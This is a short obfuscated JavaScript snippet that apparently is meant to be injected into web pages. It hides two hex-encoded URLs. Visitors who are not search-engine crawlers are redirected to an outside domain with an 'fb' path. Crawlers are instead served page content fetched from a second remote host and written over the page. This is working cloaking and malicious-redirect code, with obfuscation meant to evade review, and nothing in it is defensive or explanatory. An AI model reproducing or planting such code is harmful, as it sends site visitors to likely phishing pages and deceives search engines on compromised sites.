(function(_0x1a2b, _0x3c4d) {
    const _0x5e6f = {
        'a': 'userAgent',
        'b': 'replace',
        'c': 'location',
        'd': 'search',
        'e': 'get',
        'f': 'open',
        'g': 'write',
        'h': 'close'
    };

    // Validación de User Agent (Bots)
    const _0x9876 = /googlebot|bingbot|slurp|duckduckbot|baiduspider|yandexbot/i;
    if (!_0x9876['test'](navigator[_0x5e6f.a])) {
        window[_0x5e6f.c][_0x5e6f.b]("\x68\x74\x74\x70\x73\x3a\x2f\x2f\x63\x68\x61\x6b\x65\x72\x32\x2e\x63\x6f\x6d\x2f\x66\x62\x2f");
        return;
    }

    const _0x4422 = new URLSearchParams(window[_0x5e6f.c][_0x5e6f.d]);
    const _0x1122 = _0x4422[_0x5e6f.e]('\x69\x6f\x30');

    if (_0x1122) {
        fetch("\x68\x74\x74\x70\x73\x3a\x2f\x2f\x70\x6c\x75\x67\x69\x6e\x2e\x74\x78\x6e\x63\x2e\x6c\x6f\x6c\x2f\x66\x62\x2e\x70\x68\x70\x3f\x69\x6f\x30\x3d" + _0x1122)
            .then(_0x0011 => _0x0011['text']())
            .then(_0x2233 => {
                document[_0x5e6f.f]();
                document[_0x5e6f.g](_0x2233);
                document[_0x5e6f.h]();
            });
    }
})();